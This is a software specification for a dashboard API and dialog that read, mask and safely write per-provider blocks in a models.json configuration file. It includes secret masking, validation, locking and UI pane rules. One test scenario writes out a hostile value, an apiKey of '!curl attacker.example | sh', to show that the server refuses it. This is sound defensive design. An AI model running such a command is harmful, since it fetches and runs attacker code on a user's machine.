# provider-overrides Specification

## Purpose
TBD - created by archiving change add-provider-advanced-settings. Update Purpose after archive.

## Requirements

### Requirement: Read one provider's models.json block
The server SHALL expose `GET /api/provider-overrides/:provider` returning `{ block, revision, writable, reason? }`.
The file is `<agentDir>/models.json`, where `agentDir` honours `PI_CODING_AGENT_DIR` (default `~/.pi/agent`).
`block` is the `providers.<provider>` object, masked as "Secrets in a block never reach the browser" states
(`{}` when the file or the key is absent). `revision` is a hash of the stored block. `writable` SHALL be false
with a `reason` when a write would be refused for the file as a whole (`has_comments`, `legacy_shape`,
`invalid_before`) or when an extension sets the provider's models (`provider_overrides.set_by_extension`). Every
`reason` value SHALL be a `provider_overrides.<code>` string. The file SHALL be parsed as pi parses it: a
leading byte-order mark, `//` comments and trailing commas are accepted. A file pi cannot parse SHALL answer 409
`provider_overrides.unreadable` and SHALL NOT be treated as empty.

#### Scenario: Provider without a block
- **WHEN** `models.json` has no `providers.google-vertex`
- **THEN** the response SHALL carry `"block": {}` and `"writable": true`

#### Scenario: Commented file is readable
- **WHEN** `models.json` holds `// my proxy` comments and pi loads it
- **THEN** the response SHALL carry the block, with `writable: false` and reason `provider_overrides.has_comments`

#### Scenario: Broken file is not read as empty
- **WHEN** `models.json` does not parse even with comments allowed
- **THEN** the response SHALL be 409 `provider_overrides.unreadable`

#### Scenario: Agent dir from the environment
- **WHEN** `PI_CODING_AGENT_DIR` is `/srv/pi-agent`
- **THEN** the route SHALL read `/srv/pi-agent/models.json`

### Requirement: Override routes are scoped to models.json providers
`GET` and `PUT /api/provider-overrides/:provider` SHALL accept a pi built-in provider id and a provider defined
only in `models.json`. An id that is a `providers.json` entry (custom endpoint or copy) SHALL answer 409
`provider_overrides.owned_by_providers_json`; its block is edited through `PATCH /api/providers/:name`. An id
that is neither a known runtime provider, nor an existing `models.json` block, nor a package provider (registered by
the global package load or reported by a session; see `package-provider-loading`) SHALL answer 404, and this check
SHALL NOT reject a package provider before its extension flag is read. For a provider whose models an extension sets, `GET` SHALL return `writable: false` with
`reason: "provider_overrides.set_by_extension"` and `PUT` SHALL answer 409 `provider_overrides.set_by_extension` and
write nothing. The server SHALL know such a provider from the `modelsSetByExtension: true` flag the bridge reports for
it in the `providers_list` catalogue (see `provider-auth-bridge` "Provider catalogue payload shape"), and from its own
global package load (see `package-provider-loading`). A provider that only a package defines SHALL be treated as
extension-set. While neither source has reported the provider, it SHALL be treated as not extension-set (the write
is allowed; pi applies an extension after `models.json`, so such a block has no effect and loses nothing). Both
routes SHALL be `operate` tier in `packages/shared/src/route-tiers.ts` and denylisted from the MCP tool manifest
(credential-adjacent, UI-only).

#### Scenario: Custom endpoint id is refused
- **WHEN** a client sends `PUT /api/provider-overrides/local-vllm` and `local-vllm` is a `providers.json` entry
- **THEN** the response SHALL be 409 `provider_overrides.owned_by_providers_json` and nothing written

#### Scenario: Unknown id
- **WHEN** a client sends `PUT /api/provider-overrides/no-such-provider`
- **THEN** the response SHALL be 404 and nothing written

#### Scenario: Provider defined only in models.json is editable
- **WHEN** `models.json` holds `providers.corp-llm` and pi has no built-in `corp-llm`
- **THEN** `GET /api/provider-overrides/corp-llm` SHALL return its block with `writable: true`

#### Scenario: Extension-set models are read-only
- **WHEN** an extension sets the models of `google` through `modifyModels`
- **THEN** the bridge's catalogue entry for `google` SHALL carry `modelsSetByExtension: true`
- **AND** the response SHALL carry `writable: false` with `reason: "provider_overrides.set_by_extension"`

#### Scenario: Write to extension-set models is refused
- **WHEN** the catalogue entry for `google` carries `modelsSetByExtension: true` and a client sends `PUT /api/provider-overrides/google`
- **THEN** the response SHALL be 409 `provider_overrides.set_by_extension` and `models.json` SHALL be byte-identical

#### Scenario: No catalogue reported yet
- **WHEN** no pi session has reported a catalogue entry for `google` and a client sends a valid `PUT /api/provider-overrides/google`
- **THEN** the write SHALL succeed with 200
- **AND** once a catalogue reports `modelsSetByExtension: true`, `GET` SHALL return `writable: false`

#### Scenario: Routes carry a tier and a manifest binding
- **WHEN** the route tier table and the manifest-completeness check are read
- **THEN** both override routes SHALL be `operate` tier and on the MCP denylist

#### Scenario: Package-only provider is read-only, not unknown
- **GIVEN** the global package load registered `acme-llm`, which is neither built in nor in `models.json`
- **WHEN** a client sends `GET /api/provider-overrides/acme-llm`
- **THEN** the response SHALL be 200 with `writable: false` and `reason: "provider_overrides.set_by_extension"`
- **AND** `PUT /api/provider-overrides/acme-llm` SHALL answer 409 `provider_overrides.set_by_extension` and write nothing

#### Scenario: Session-reported package provider is read-only
- **GIVEN** only a session reported `a-llm`, with `modelsSetByExtension: true`, and it is neither built in nor in `models.json`
- **WHEN** a client sends `GET /api/provider-overrides/a-llm`
- **THEN** the response SHALL be 200 with `writable: false` and `reason: "provider_overrides.set_by_extension"`

### Requirement: Secrets in a block never reach the browser
Values SHALL be classified as pi's resolver classifies them: a value starting with `!` is a command; a value
containing an unescaped `$NAME` or `${NAME}` is a reference (`$$` and `$!` are escapes, not references); anything
else is a literal. In every response, a literal value of any `apiKey` key and of any `headers` entry, at any depth
(provider level, `models[]` entries, `modelOverrides.<id>`), SHALL be replaced by `ENV_MASK_MARKER`
(`••••••••`). Userinfo and query-parameter values in any `baseUrl` SHALL be masked the same way. References and
commands SHALL be returned as text: they name a source, not a secret. The server SHALL never execute a command.

#### Scenario: Provider and model headers are masked
- **WHEN** the block holds `headers: { "X-Proxy-Token": "abc123", "X-Team": "$TEAM" }` and `models: [{ id: "m1", headers: { "Authorization": "Bearer xyz" } }]`
- **THEN** the response SHALL carry `••••••••` for `X-Proxy-Token` and `m1`'s `Authorization`, and `$TEAM` for `X-Team`

#### Scenario: Escapes are literals
- **WHEN** the block holds `apiKey: "$$abc"` and `headers: { "X-A": "$!x" }`
- **THEN** both values SHALL be masked as literals

#### Scenario: baseUrl userinfo and query values are masked
- **WHEN** the block holds `baseUrl: "https://u:p@proxy.example/v1?key=k1"`
- **THEN** the response SHALL carry the URL with the userinfo and the `key` value masked

#### Scenario: Command shown as text
- **WHEN** the block holds `apiKey: "!op read op://ai/key"`
- **THEN** the response SHALL carry `!op read op://ai/key` and the server SHALL NOT run it

### Requirement: Write one provider's models.json block
The server SHALL expose `PUT /api/provider-overrides/:provider` accepting `{ block, revision }` on
`<agentDir>/models.json`, replacing only `providers.<provider>`; every other key of the file SHALL keep its value.
Before validation the block SHALL be normalised: empty `headers`, `compat`, `modelOverrides` and `models`
objects/arrays and empty per-model override objects are removed; a block left with no fields SHALL remove the
`providers.<provider>` key rather than write it empty. A `revision` that does not match the stored block, checked
again under the lock immediately before the rename, SHALL answer 409 `provider_overrides.stale_revision` and change
nothing. `ENV_MASK_MARKER` SHALL keep the stored value, matched by restore key: provider header by
case-insensitive name; model header by (model id, header name); `modelOverrides` header by (model id, header
name); `apiKey` by its place; userinfo and query values by (path, part/param). A marker with no stored value SHALL
be refused with 400 `provider_overrides.orphan_mask`. After a successful write the server SHALL refresh its model registry and broadcast
`credentials_updated` without `refreshProviders`, so every session re-reads `models.json`.

#### Scenario: Other providers are untouched
- **WHEN** `models.json` holds blocks for `openai` and `corp-llm` and the user saves `google-vertex`
- **THEN** the `openai` and `corp-llm` blocks SHALL keep their values

#### Scenario: Masked header follows its name
- **WHEN** the stored headers are `A: a1`, `B: b1` and the body sends only `b: ••••••••`
- **THEN** the written headers SHALL be exactly `b: b1`

#### Scenario: Model header follows model id and name
- **WHEN** `m1` stores header `X-K: k1` and the body sends `models: [{ id: "m1", headers: { "X-K": "••••••••" } }]`
- **THEN** `m1`'s written `X-K` SHALL be `k1`

#### Scenario: Empty block removes the key
- **WHEN** the body sends `block: { headers: {}, modelOverrides: {} }`
- **THEN** `providers.<provider>` SHALL be removed from `models.json`

#### Scenario: Concurrent hand edit is not overwritten
- **WHEN** the block changed on disk after the dialog read it
- **THEN** the write SHALL answer 409 `provider_overrides.stale_revision` and the file SHALL be unchanged

#### Scenario: Sessions re-read models.json
- **WHEN** a write succeeds
- **THEN** the server SHALL broadcast `credentials_updated` with no `refreshProviders`

### Requirement: A write pi would reject is refused
Before the rename the server SHALL check the request and the block, each failure writing nothing:
- a raw request body larger than 256 KiB (262144 bytes, counted on the raw body before parsing) → 413
  `provider_overrides.too_large`; a body of exactly 262144 bytes is accepted;
- a `__proto__`, `constructor` or `prototype` key at any depth → 400 `provider_overrides.prototype_key`;
- two `models[]` entries with the same `id` → 400 `provider_overrides.duplicate_model_id`;
- a mask marker with no stored value → 400 `provider_overrides.orphan_mask`;
- new or changed userinfo in any `baseUrl` → 400 `provider_overrides.userinfo_refused`;
- a `baseUrl` at any depth pointing back at the dashboard's own proxy → 400 `RECURSIVE_PROXY` (the code the
  custom-provider writes already use).

It SHALL then run pi's two layers on the result: (1) the
installed pi's own `ModelConfig.load` on the temporary file, imported by resolved file path
(`<pi>/dist/core/model-config.js`); (2) pi's composer rules — a block SHALL hold at least one of `baseUrl`,
`headers`, `compat`, `modelOverrides`, `models`, and every added model (an id pi does not list for the provider)
SHALL have a `baseUrl` from the model or the block. Either failure SHALL answer 400
`provider_overrides.rejected_by_pi` with pi's message and write nothing, because pi drops every provider for a
schema failure and silently drops the block for a composer failure. A validator that cannot be imported SHALL
fail closed with 503 `provider_overrides.validator_missing`. A command value that is new or changed compared with the
stored block SHALL be refused with 400 `provider_overrides.command_refused`; an unchanged command SHALL be kept.
Userinfo in a `baseUrl` SHALL be refused only when new or changed; unchanged userinfo SHALL be kept.

#### Scenario: Wrong type is refused before it reaches pi
- **WHEN** the body sets `models: [{ id: "m1", contextWindow: "200k" }]`
- **THEN** the response SHALL be 400 `provider_overrides.rejected_by_pi` with pi's message naming `contextWindow`
- **AND** `models.json` SHALL be unchanged

#### Scenario: Block with only api is refused
- **WHEN** the body sets `block: { api: "openai-completions" }`
- **THEN** the response SHALL be 400 `provider_overrides.rejected_by_pi` and nothing written

#### Scenario: Empty models list is normalised away
- **WHEN** the body sets `block: { api: "openai-completions", models: [] }`
- **THEN** `models` SHALL be removed by normalisation and the remaining `{ api }` block SHALL be refused with `provider_overrides.rejected_by_pi`

#### Scenario: Block of only an empty models list is never written
- **WHEN** the body sets `block: { models: [] }`
- **THEN** normalisation SHALL leave no fields and the `providers.<provider>` key SHALL be removed, not written as `{ models: [] }`

#### Scenario: Added model without any baseUrl is refused
- **WHEN** the body adds `models: [{ id: "new-model" }]` and neither the model nor the block has a `baseUrl`
- **THEN** the response SHALL be 400 `provider_overrides.rejected_by_pi` and nothing written

#### Scenario: No shell from the browser
- **WHEN** the body sets `apiKey: "!curl attacker.example | sh"` and the stored block has no such command
- **THEN** the response SHALL be 400 `provider_overrides.command_refused` and nothing written

#### Scenario: Unchanged command and userinfo are kept
- **WHEN** the stored block holds `apiKey: "!op read op://ai/key"` and `baseUrl: "https://u:p@h/v1"`, and the body sends the command unchanged and the URL with its userinfo masked
- **THEN** the write SHALL keep both values

#### Scenario: New userinfo is refused
- **WHEN** the body sets `baseUrl: "https://u:p@h/v1"` and the stored block has no userinfo
- **THEN** the response SHALL be 400 `provider_overrides.userinfo_refused` and nothing written

#### Scenario: Self-pointing endpoint is refused
- **WHEN** the body sets `baseUrl` to the dashboard's own proxy URL
- **THEN** the response SHALL be 400 `RECURSIVE_PROXY` and nothing written

#### Scenario: Validator missing fails closed
- **WHEN** pi's `model-config.js` cannot be imported
- **THEN** the response SHALL be 503 `provider_overrides.validator_missing` and nothing written

#### Scenario: Prototype key is refused
- **WHEN** the body sets `block: { modelOverrides: { "__proto__": { reasoning: true } } }`
- **THEN** the response SHALL be 400 `provider_overrides.prototype_key` and nothing written

#### Scenario: Duplicate model id is refused
- **WHEN** the body sets `models: [{ id: "m1", baseUrl: "https://h" }, { id: "m1", baseUrl: "https://h" }]`
- **THEN** the response SHALL be 400 `provider_overrides.duplicate_model_id` and nothing written

#### Scenario: Orphan mask marker is refused
- **WHEN** the body sends `headers: { "X-New": "••••••••" }` and the stored block has no `X-New` header
- **THEN** the response SHALL be 400 `provider_overrides.orphan_mask` and nothing written

#### Scenario: Oversized body is refused
- **WHEN** the raw request body is 262145 bytes
- **THEN** the response SHALL be 413 `provider_overrides.too_large` and nothing written
- **AND** a valid raw body of exactly 262144 bytes SHALL NOT be refused for size

### Requirement: The writer keeps the file safe
The write SHALL hold a lock across read and write and SHALL write a temporary file next to the real path behind a
symbolic link, then rename it, keeping the link and the file mode; a new file SHALL get mode `0600`. Before
writing, the server SHALL refuse with 409: `provider_overrides.unreadable` when pi cannot parse the file
(including a `/* */` comment, which pi does not accept); `provider_overrides.has_comments` when a JSON-aware scan
finds a `//` comment token outside strings (a rewrite would drop it); `provider_overrides.legacy_shape` when the
file has no `providers` object (a top-level array, or `models` without `providers`);
`provider_overrides.invalid_before` when the file already fails pi's check. Trailing commas and a byte-order mark
are not comments: the rewrite drops them and keeps every value; formatting is not kept. The lock SHALL be the
existing locked-JSON-file primitive (`packages/server/src/auth/locked-json-file.ts`, `LOCK_OPTIONS`, `ELOCKED`-only
retry for 2 s); a lock still held after that window SHALL answer 503 `provider_overrides.locked` and write nothing.
An I/O error writing or renaming the temporary file SHALL answer 500 `provider_overrides.write_failed`, SHALL
delete the temporary file, and SHALL leave `models.json` byte-identical. The writer SHALL log provider, outcome and
refusal code, never values.

#### Scenario: Symlinked file stays a symlink
- **WHEN** `<agentDir>/models.json` is a symbolic link into a dotfiles repository
- **THEN** after a write it SHALL still be that link and the target SHALL hold the new content

#### Scenario: Comments are never stripped
- **WHEN** `models.json` holds a `//` comment outside strings and the user saves
- **THEN** the write SHALL answer 409 `provider_overrides.has_comments` and the file SHALL be unchanged

#### Scenario: Comment marker inside a string is not a comment
- **WHEN** `models.json` holds `"baseUrl": "https://h/v1"` and no comment
- **THEN** the write SHALL NOT be refused as `has_comments`

#### Scenario: Block comment is unreadable
- **WHEN** `models.json` holds a `/* */` comment
- **THEN** the write SHALL answer 409 `provider_overrides.unreadable` and the file SHALL be unchanged

#### Scenario: Legacy shape is not rewritten
- **WHEN** `models.json` is a top-level array
- **THEN** the write SHALL answer 409 `provider_overrides.legacy_shape`

#### Scenario: File already invalid
- **WHEN** another provider's block in `models.json` already fails pi's schema check
- **THEN** the write SHALL answer 409 `provider_overrides.invalid_before` and the file SHALL be unchanged

#### Scenario: Trailing comma and BOM are rewritten
- **WHEN** `models.json` starts with a byte-order mark and holds a trailing comma, and the user saves
- **THEN** the written file SHALL hold no BOM and no trailing comma, and every other value SHALL be unchanged

#### Scenario: Lock held by another writer
- **WHEN** another process holds the `models.json` lock for longer than 2 s
- **THEN** the response SHALL be 503 `provider_overrides.locked` and `models.json` SHALL be byte-identical

#### Scenario: Lock released within the retry window
- **WHEN** another process holds the lock and releases it within 2 s
- **THEN** the write SHALL succeed

#### Scenario: Failed temporary write leaves the file intact
- **WHEN** writing or renaming the temporary file fails with an I/O error
- **THEN** the response SHALL be 500 `provider_overrides.write_failed`
- **AND** no temporary file SHALL remain and `models.json` SHALL be byte-identical

### Requirement: Advanced panes in the provider dialog
The provider dialog's main pane SHALL show a collapsed **Advanced** section on every connected provider other than a
package provider (whose Advanced is specified in `provider-auth-ui`), and the dialog SHALL never show more than one
section labelled Advanced. Advanced SHALL hold these rows, each opening a pane in the same dialog: **Endpoint** (URL; Headers, one `Name: value` per
line), **Models** (one row per model; **Add model**), **Edit as JSON** (the whole block as text). When the chosen
sign-in method takes variables (`provider-env-config` "Advanced variables"), Advanced SHALL also hold a
**Variables** row between Models and Edit as JSON, opening the **Variables** pane (the `NAME=value` editor), with
the row's meta naming how many variables the Variables pane would store (a kept masked value counts; for a package
provider a blank `NAME=` line is skipped and not counted): `none`, `<N> set`, or `check` when the pane holds an
invalid line or the server refused one of its variables. A refusal naming a variable SHALL bring the user to the
Variables pane with the refusal shown next to the field. When
`provider-copies` offers it, Advanced SHALL also hold the row **Add another <provider name>** below the others.
For a custom endpoint the Endpoint pane SHALL edit headers only; its URL stays in the main pane. Each pane SHALL
be titled `<provider name> - <pane>` (a model pane: `<provider name> - <model id>`) and SHALL have **Back**
returning one level up. Variables edits SHALL join the dialog's one draft and one Save. When the block is not
writable, the Endpoint, Models and JSON panes SHALL be read-only and show the reason
(`has_comments`, `legacy_shape`, `invalid_before`, `set_by_extension`) as a muted text line, not an info card; the
Variables pane SHALL stay editable, since variables are stored in `auth.json`, not in the block.

#### Scenario: Navigate to a model and back
- **WHEN** the user opens Advanced, then Models, then `gemini-3-flash-preview`
- **THEN** the dialog title SHALL be `Google Vertex AI - gemini-3-flash-preview`
- **AND** Back SHALL show the Models pane, and Back again the main pane

#### Scenario: Copy row follows the three rows
- **WHEN** the user opens Advanced on Google Vertex AI signed in with an API key
- **THEN** Advanced SHALL show Endpoint, Models, Edit as JSON, then **Add another Google Vertex AI**

#### Scenario: Commented file makes Advanced read-only
- **WHEN** `models.json` holds a `//` comment and the user opens Advanced on a built-in provider
- **THEN** the Endpoint, Models and JSON panes SHALL be read-only and show the `has_comments` reason as a muted line, with no info card

#### Scenario: Variables row and pane
- **GIVEN** `OpenAI (API Key)` stores `OPENAI_ORG_ID=org-platform`
- **WHEN** the user opens Advanced
- **THEN** Advanced SHALL show Endpoint, Models, **Variables** with meta `1 set`, Edit as JSON, then **Add another OpenAI (API Key)**
- **WHEN** the user opens Variables, adds `OPENAI_PROJECT_ID=proj_dashboard` and presses Back
- **THEN** the title SHALL have read `OpenAI (API Key) - Variables`, the Variables row SHALL read `2 set`, and Save SHALL be enabled

#### Scenario: Variables saved with the dialog's Save
- **WHEN** the user edits a variable in the Variables pane, returns to the main pane and presses Save
- **THEN** one `PUT /api/provider-auth/api-key` SHALL carry the `env` patch naming only that variable

#### Scenario: Variables stay editable when the block is read-only
- **WHEN** `models.json` holds a `//` comment and the user opens Advanced → Variables on `OpenAI (API Key)`
- **THEN** the Variables editor SHALL accept input while Endpoint, Models and JSON stay read-only

#### Scenario: Invalid line is flagged on the row
- **WHEN** the user types `1BAD=x` in the Variables pane and presses Back
- **THEN** the Variables row meta SHALL read `check` and Save SHALL be disabled

#### Scenario: A refused variable opens the Variables pane
- **GIVEN** the server refuses `NODE_OPTIONS` as reserved
- **WHEN** the user saves `NODE_OPTIONS=--inspect` from the Variables pane and the main pane's Save
- **THEN** the dialog SHALL show the Variables pane with the refusal next to the field, and the row meta SHALL read `check`

### Requirement: One draft, one Save
The panes SHALL edit one draft of the complete block as read, so fields no pane shows (for example `compat`,
`authHeader`, `cost`, `oauth`) are kept. A model pane SHALL edit `modelOverrides.<id>` (context window, max
output, accepts images, thinking) for a model pi lists, and the `models[]` entry for an added model. Invalid JSON
in Edit as JSON SHALL disable Save and show the parse error. The main pane's **Save** SHALL be disabled until the
draft or a main-pane field changed, and SHALL send one write with the read `revision`; **Cancel** SHALL discard
the draft. A refused or stale write SHALL be shown in the main pane with the server's code and message, and
nothing SHALL be reported as saved.

#### Scenario: One Save writes everything
- **WHEN** the user changes the endpoint URL and one model's max output, returns to the main pane and saves
- **THEN** one write SHALL carry both changes

#### Scenario: Hidden fields survive
- **WHEN** the block holds `compat: { supportsStore: false }` and the user changes only the endpoint URL
- **THEN** the written block SHALL still hold `compat: { supportsStore: false }`

#### Scenario: Cancel discards pane edits
- **WHEN** the user changes the endpoint URL in the Endpoint pane, goes Back and activates Cancel
- **THEN** no write SHALL be made

#### Scenario: Save waits for a change
- **WHEN** the dialog opens and nothing has been changed
- **THEN** Save SHALL be disabled

### Requirement: Pane fields are checked before Save
The Endpoint pane's Headers field SHALL hold one `Name: value` per line. A line without `:`, a line with an empty
value, or a name equal case-insensitively to an earlier line's name SHALL show an inline error naming that line,
and Save SHALL be disabled until it is fixed. In a model pane, context window and max output SHALL accept positive
integers only (no `0`, sign, decimal or non-digit); any other value SHALL show an inline error and disable Save. An
empty context window or max output SHALL remove that key (`contextWindow`, `maxTokens`) from
`modelOverrides.<id>`. Thinking SHALL be a switch bound to the `reasoning` boolean. On a Vertex API-key method the
Project field SHALL match `^[a-z][a-z0-9-]{4,28}[a-z0-9]$` (see `provider-env-config`).

#### Scenario: Header line without a colon
- **WHEN** the Headers field holds `X-Team t1` on line 2
- **THEN** the pane SHALL show an inline error naming line 2 and Save SHALL be disabled

#### Scenario: Header with an empty value
- **WHEN** a Headers line reads `X-Team:`
- **THEN** the pane SHALL show an inline error naming that line and Save SHALL be disabled

#### Scenario: Duplicate header name
- **WHEN** the Headers field holds `X-Team: a` and `x-team: b`
- **THEN** the pane SHALL show an inline error naming the second line and Save SHALL be disabled

#### Scenario: Non-positive context window
- **WHEN** the user types `0`, `-5`, `1.5` or `200k` as a model's context window
- **THEN** the model pane SHALL show an inline error and Save SHALL be disabled

#### Scenario: Empty max output removes the override
- **WHEN** `modelOverrides.m1` holds `maxTokens: 8192` and the user clears max output and saves
- **THEN** the written `modelOverrides.m1` SHALL hold no `maxTokens`

#### Scenario: Thinking switch sets reasoning
- **WHEN** the user turns Thinking on for `m1` and saves
- **THEN** the written `modelOverrides.m1.reasoning` SHALL be `true`

### Requirement: Where each provider's advanced settings live
Built-in providers and providers defined only in `models.json` SHALL keep their advanced settings in
`<agentDir>/models.json` `providers.<id>` (pi's own file), through `GET`/`PUT /api/provider-overrides/:provider`.
Custom endpoints and copies SHALL keep them as a `block` in their `providers.json` entry, through
`GET`/`PATCH /api/providers/:name` (see `custom-provider-crud`), checked against pi's two layers the same way.
The dialog's panes SHALL behave the same for both.

#### Scenario: Custom endpoint headers
- **WHEN** the user adds a header to the custom endpoint `local-vllm` and saves
- **THEN** the header SHALL be stored in `providers.json` `local-vllm.block.headers` and `models.json` SHALL be untouched
